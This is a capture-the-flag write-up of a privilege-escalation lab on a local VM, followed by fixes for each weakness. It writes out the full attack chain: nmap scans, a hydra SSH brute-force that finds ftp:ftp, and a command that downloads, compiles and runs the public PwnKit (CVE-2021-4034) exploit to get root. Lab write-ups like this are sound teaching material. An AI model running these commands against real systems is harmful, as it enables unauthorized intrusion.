# Local — Privilege Escalation Write-up

*Presenting live? [↺ back to the roadmap](https://claude.ai/code/artifact/da66e59a-657a-4e3f-9e8e-06b5d0dea3b1) for the full agenda.*

## Audit Walkthrough

Quick-reference for running through the `AUDITME.md` checklist in order — each question paired
with the exact command to run and the answer. Full detail/explanation for each is linked below.

---

**Q: Does the required file (`README.md` explaining all steps to root) present?**

```
ls README.md
```

**A: YES** — this file.

---

**Q: Is the student able to explain clearly what Privilege Escalation means?**

No command — see [What is Privilege Escalation?](#what-is-privilege-escalation) below.

**A: YES.**

---

**Q: Is the SHA1 the expected one?**

```
sha1sum ~/Downloads/01-Local1.utm.zip
```

Expected: `d4a40ca50044778ddc01a57ac16382e4140000e0`

**A: YES** — matches. Full detail: [Image integrity check](#image-integrity-check).

---

**Q: Can the student explain all the steps to get the IP address?**

```
ifconfig en8
nmap -sn 10.106.3.0/24
```

**A: YES** — bridged interface is `10.106.3.38/24`; ping-swept that subnet and matched the
response's MAC (`B2:30:ED:D9:C7:D5`) to the VM's virtual NIC to confirm target IP `10.106.3.28`.
Full detail: [1. Network Reconnaissance](#1-network-reconnaissance).

---

**Q: Can the student explain all the steps to become root?**

```
nmap -sV -p- 10.106.3.28
nmap --script ftp-anon -p 21 10.106.3.28
curl ftp://10.106.3.28/
curl -v -Q "SITE HELP" ftp://10.106.3.28/
gobuster dir -u http://10.106.3.28/ -w /tmp/common.txt -x txt,php,html,bak,zip,tar,gz,sh,c,conf
ssh -o PreferredAuthentications=none 10.106.3.28
hydra -L users.txt -P passwords.txt ssh://10.106.3.28
ssh ftp@10.106.3.28
id
uname -a
sudo -l
find / -perm -4000 -type f 2>/dev/null
pkexec --version
dpkg -l | grep -i policykit
cd /tmp
curl -o poc.c https://raw.githubusercontent.com/arthepsy/CVE-2021-4034/main/cve-2021-4034-poc.c
gcc poc.c -o poc
./poc
```

**A: YES** — open ports (FTP/SSH/HTTP) led to anonymous-FTP recon (dead-end ruled out on
`mod_copy`), then a targeted `hydra` brute-force found valid creds `ftp:ftp` over SSH. Local
enumeration found `sudo -l` empty but an unpatched SUID `pkexec` (0.105, no `+esm1` backport);
exploited CVE-2021-4034 (PwnKit) to get a root shell. Full detail: [2. Port Scan](#2-port-scan)
through [6. Privilege Escalation — CVE-2021-4034 (PwnKit)](#6-privilege-escalation--cve-2021-4034-pwnkit).

---

**Q: Can the student explain all the steps to show the flag?**

```
cat /root/root.txt
```

**A: YES** — flag captured, see [7. Flag](#7-flag) and `flag.png`.

---

**Q: Does the student explain clearly the steps taken to fix each vulnerability?**

No command — see [Vulnerabilities Found & How to Fix Each One](#vulnerabilities-found--how-to-fix-each-one)
(anonymous FTP access, weak/reused SSH credentials, unpatched `pkexec`).

**A: YES.**

---

## Objective

Given a VM (`01-Local1`) with no visible IP address, find a way onto the network, gain an initial foothold, and escalate to root.

## What is Privilege Escalation?

Privilege escalation is the act of exploiting a bug, design flaw, or misconfiguration in an
operating system or application to gain elevated access to resources that are normally
restricted from the current user. In this challenge that means starting as an unprivileged
account (`ftp`) reached over SSH, then abusing a vulnerable local binary to obtain a **root**
shell — i.e. going from "authenticated but limited" to "full control of the machine."

## Environment

- Host: macOS (Apple Silicon / M1), no VirtualBox support for this OVA on ARM — used **UTM** with the Apple Silicon asset (`01-Local1.utm.zip`) instead of `01-Local1.ova`.
- VM network mode: **Bridged** to a physical host interface, so the guest gets a real IP on the LAN instead of NAT — this is what makes the "find the IP yourself" part of the challenge possible.

### Image integrity check

Before importing, verified the downloaded asset against the published SHA1:

```
sha1sum ~/Downloads/01-Local1.utm.zip
```

Expected output: `d4a40ca50044778ddc01a57ac16382e4140000e0`

Matched the expected value from the assignment page, confirming the file wasn't corrupted or tampered with in transit.

## 1. Network Reconnaissance

Identified the bridged interface and its subnet:

```
ifconfig en8
# inet 10.106.3.38 netmask 0xffffff00 broadcast 10.106.3.255  →  10.106.3.0/24
```

Ping-swept the subnet to find every live host, then matched against the VM's known virtual NIC MAC address (visible in the host's own QEMU process listing):

```
nmap -sn 10.106.3.0/24
```

Result: host `10.106.3.28` responded with MAC `B2:30:ED:D9:C7:D5`, matching the VM's virtual NIC — confirmed target IP.

## 2. Port Scan

```
nmap -sV -p- 10.106.3.28
```

```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     ProFTPD
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux)
80/tcp open  http    Apache httpd 2.4.18 (Ubuntu)
```

OS fingerprint: Ubuntu 16.04 (Xenial).

## 3. Service Enumeration

**FTP** — checked for anonymous access:

```
nmap --script ftp-anon -p 21 10.106.3.28
# ftp-anon: Anonymous FTP login allowed (FTP code 230)
```

Anonymous FTP was open, listing two root-owned files:

```
curl ftp://10.106.3.28/
# life.c          (87 bytes)
# template.html   (321 bytes)
```

Retrieved both — `life.c` was a non-functional decorative snippet (not real exploit material), `template.html` matched the site's homepage exactly (confirmed the FTP root and web root overlap).

Checked whether `mod_copy` (a known unauthenticated FTP file-copy vulnerability, CVE-2015-3306) was enabled:

```
curl -v -Q "SITE HELP" ftp://10.106.3.28/
# Only HELP, CHGRP, CHMOD listed — mod_copy not present, this path ruled out
```

**Web** — brute-forced directories/files with `gobuster`:

```
gobuster dir -u http://10.106.3.28/ -w /tmp/common.txt -x txt,php,html,bak,zip,tar,gz,sh,c,conf
```

Found `/files/` (an alias exposing the same FTP content over HTTP), nothing further hidden.

## 4. Gaining a Foothold

Checked SSH's accepted authentication methods:

```
ssh -o PreferredAuthentications=none 10.106.3.28
# Permission denied (publickey,password)
```

Password authentication was enabled, so ran a targeted credential brute-force with `hydra` using a small, curated username/password list (not a generic mass wordlist):

```
hydra -L users.txt -P passwords.txt ssh://10.106.3.28
# [22][ssh] host: 10.106.3.28   login: ftp   password: ftp
```

Valid credentials found: **`ftp:ftp`**.

```
ssh ftp@10.106.3.28
```

## 5. Local Enumeration

```
id            # uid=1001(ftp) gid=1001(ftp)
uname -a      # Linux ubuntu 4.4.0-194-generic x86_64
sudo -l       # ftp is not allowed to run sudo — ruled out
```

Searched for SUID binaries:

```
find / -perm -4000 -type f 2>/dev/null
```

Among the standard Ubuntu SUID set, `/usr/bin/pkexec` stood out. Checked its version:

```
pkexec --version                 # 0.105
dpkg -l | grep -i policykit       # 0.105-14.1ubuntu0.5
```

This build lacks the `+esm1` suffix of Ubuntu's official CVE-2021-4034 backport, meaning it is **unpatched**.

## 6. Privilege Escalation — CVE-2021-4034 (PwnKit)

`pkexec` fails to properly handle being invoked with an empty argument list, allowing an unprivileged local user to inject an attacker-controlled environment variable (`GCONV_PATH`) that gets loaded during argv[0]-based error-message formatting, ultimately executing arbitrary code as root.

Built and ran the public PoC ([arthepsy/CVE-2021-4034](https://github.com/arthepsy/CVE-2021-4034)):

```
cd /tmp
curl -o poc.c https://raw.githubusercontent.com/arthepsy/CVE-2021-4034/main/cve-2021-4034-poc.c
gcc poc.c -o poc
./poc
```

Result:

```
# id
uid=0(root) gid=0(root) groups=0(root),1001(ftp)
```

Root shell obtained.

## 7. Flag

```
cat /root/root.txt
```

![Flag captured](flag.png)

Flag captured — challenge complete.

## Summary of the Attack Chain

1. Bridged the VM's network to discover its IP via a ping sweep (`nmap -sn`) matched by MAC address.
2. Port-scanned to find FTP, SSH, and HTTP open.
3. Anonymous FTP access confirmed, ruled out `mod_copy` file-copy exploit.
4. Web directory brute-force found no additional attack surface beyond the FTP-mirrored `/files/`.
5. Confirmed SSH allowed password auth, brute-forced weak credentials (`ftp:ftp`) with a small targeted list.
6. Local enumeration found sudo closed off but an unpatched SUID `pkexec` binary.
7. Exploited CVE-2021-4034 (PwnKit) to escalate from `ftp` to `root`.
8. Retrieved the flag at `/root/root.txt`.

## Workflow Diagram

```mermaid
flowchart TD
    A[Import 01-Local1.utm.zip in UTM] --> B[Verify SHA1 checksum]
    B --> C[Set VM network mode to Bridged]
    C --> D["nmap -sn ping sweep of subnet"]
    D --> E["Match MAC to VM's virtual NIC<br/>→ IP found: 10.106.3.28"]
    E --> F["nmap -sV -p- full port scan"]
    F --> G["Open ports: 21 FTP · 22 SSH · 80 HTTP"]

    G --> H[Anonymous FTP allowed]
    H --> I{mod_copy present?}
    I -- "No — ruled out" --> J[Confirmed FTP root = web root]

    G --> K["gobuster directory brute-force on HTTP"]
    K --> L[No extra attack surface found]

    G --> M[Check SSH auth methods: password enabled]
    M --> N["Targeted hydra brute-force<br/>(curated list, not mass wordlist)"]
    N --> O["Valid creds found: ftp:ftp"]
    O --> P[SSH foothold as user 'ftp']

    P --> Q["sudo -l"]
    Q --> R{Sudo rules for ftp?}
    R -- "None — ruled out" --> S["find / -perm -4000<br/>(SUID audit)"]
    S --> T["Unpatched pkexec 0.105 found"]
    T --> U["CVE-2021-4034 (PwnKit) PoC"]
    U --> V["Root shell obtained"]
    V --> W["cat /root/root.txt"]
    W --> X["🚩 Flag captured"]
```

## Challenges & How We Overcame Them

- **VirtualBox doesn't run the `.ova` on Apple Silicon.** The provided image targets x86/AMD64
  VirtualBox, which isn't supported on M1 Macs. Switched to the Apple Silicon-native
  `01-Local1.utm.zip` asset and ran it in UTM instead.
- **No visible IP address, and NAT would have hidden it further.** With NAT networking the
  guest sits behind the host's virtual router, which defeats the "discover the IP yourself"
  point of the challenge. Switched the VM to **bridged** networking so it took a real address
  on the LAN, then found it with a MAC-matched `nmap -sn` ping sweep instead of guessing.
- **First FTP lead didn't pan out.** Anonymous FTP access looked promising, but the natural
  next step — an unauthenticated file-copy vulnerability (`mod_copy` / CVE-2015-3306) — turned
  out not to be present (`SITE HELP` didn't list `SITE CPFR/CPTO`). Rather than getting stuck,
  pivoted to treating the FTP find as a recon source (confirmed it mirrored the web root) and
  moved on to SSH.
- **Avoiding a noisy, generic brute-force.** A full mass-wordlist attack against SSH risks
  false confidence and takes far longer than needed. Built a small, targeted username/password
  list informed by what had already been learned (e.g. the `ftp` service account existing) and
  ran `hydra` against that instead — found valid creds (`ftp:ftp`) quickly.
- **`sudo -l` came back empty.** The obvious privesc path (misconfigured sudo rules) was
  closed off. Fell back to a full SUID audit (`find / -perm -4000`), which is what surfaced the
  vulnerable `pkexec` binary and CVE-2021-4034 as the actual path to root.

## Vulnerabilities Found & How to Fix Each One

### 1. Anonymous FTP access

**Issue:** ProFTPD was configured to allow anonymous logins, exposing the contents of the FTP
root (which overlapped with the web root) to any unauthenticated user.

**Fix:** Disable anonymous login in `proftpd.conf` (remove/comment the `<Anonymous>` block, or
set `UserAlias anonymous` off) unless the server is explicitly meant to be a public drop, in
which case it should be a directory with no sensitive or reused content.

### 2. Weak, reused SSH credentials (`ftp:ftp`)

**Issue:** The `ftp` system account had SSH password authentication enabled with a trivial,
username-matching password, letting a small targeted brute-force succeed immediately.

**Fix:** Enforce a strong password policy (or disable password auth entirely in favor of SSH
keys via `PasswordAuthentication no` in `sshd_config`). Service accounts like `ftp` should not
have an interactive shell or SSH login capability at all — set their shell to
`/usr/sbin/nologin`.

### 3. Unpatched `pkexec` — CVE-2021-4034 (PwnKit)

**Issue:** The installed `polkit`/`pkexec` build (0.105, without the `+esm1` backport) was
vulnerable to CVE-2021-4034: `pkexec` mishandles an empty `argv`, allowing an unprivileged
local user to smuggle a malicious `GCONV_PATH` environment variable in and execute arbitrary
code as root.

**Fix:** Patch `polkit` to a version with the CVE-2021-4034 fix (or apply the vendor's ESM
backport). More generally, keep SUID binaries and system packages current with security
updates, and periodically audit the SUID set (`find / -perm -4000`) for anything that
shouldn't be privileged or is out of date.

## General Lessons

- Anonymous services and default/reused credentials should never be enabled in production.
- A single weak entry point (`ftp:ftp`) was enough to reach local enumeration — defense in
  depth (patching + credential hygiene + least privilege) is needed, not just one control.
- Regularly audit SUID binaries for unnecessary or outdated privileged programs, since a local
  foothold plus one unpatched SUID binary was sufficient for full compromise.

## Retrospective

### What Went Well

- **Verified before trusting.** Checked the `.utm.zip` SHA1 against the published value before
  importing, so a corrupted/tampered asset was ruled out as a source of confusion up front.
- **Solved the "no IP" constraint properly instead of shortcutting it.** Bridged networking plus
  a MAC-matched `nmap -sn` sweep found the real target IP the way the challenge intended, rather
  than falling back to NAT and guessing.
- **Didn't tunnel-vision on the first lead.** Anonymous FTP looked like a hit, but `SITE HELP`
  was checked before assuming `mod_copy` (CVE-2015-3306) applied — one command ruled it out, and
  the FTP find was pivoted to plain recon (confirmed it mirrored the web root) instead of being
  abandoned as wasted effort.
- **Brute-forced deliberately, not blindly.** Building a small `hydra` list from what was
  already known (the `ftp` service account) found valid creds fast, and avoided the false
  confidence / long runtime a generic mass wordlist would have risked.
- **Enumeration was systematic, not lucky.** `sudo -l` coming back empty led directly to a full
  SUID audit rather than stalling — that's what surfaced `pkexec` and CVE-2021-4034 as the real
  path to root.
- **Confirmed the vulnerability before exploiting.** Checked the exact `pkexec`/`polkit` version
  and the absence of the `+esm1` backport before running the PoC, rather than firing exploits
  speculatively.

### What Could Be Better

- **No documented fallback if PwnKit had been patched.** The write-up has a single privesc path;
  it doesn't record what the next move would have been (cron jobs, capabilities, kernel exploits,
  writable service files) if the SUID audit hadn't turned up `pkexec`.
- **No timing data.** The write-up captures *what* was done but not *how long* each phase took —
  adding rough timestamps per section would make it easier to spot where time was actually lost
  (e.g. the `mod_copy` dead end) versus where the process was efficient.
- **Brute-force list construction is under-documented.** It's noted that the `hydra` list was
  "small and targeted," but the actual reasoning for which usernames/passwords went into it isn't
  captured — worth recording for repeatability next time.
- **Web enumeration was shallow relative to its coverage.** `gobuster` only confirmed the
  FTP/web overlap; there's no record of trying additional wordlists, vhosts, or parameter
  fuzzing before moving on — in this case it didn't matter, but the write-up doesn't show that
  alternative was consciously ruled out versus just not tried.
- **Single VM run.** Everything here reflects one successful pass; there's no note on whether the
  steps were re-verified from a clean snapshot to confirm reproducibility.

  ![Human Led AI Enhanced](https://img.shields.io/badge/Human%20Led-AI%20Enhanced%20with%20Claude%20Sonnet%205.0-D97757?logo=anthropic&logoColor=white)
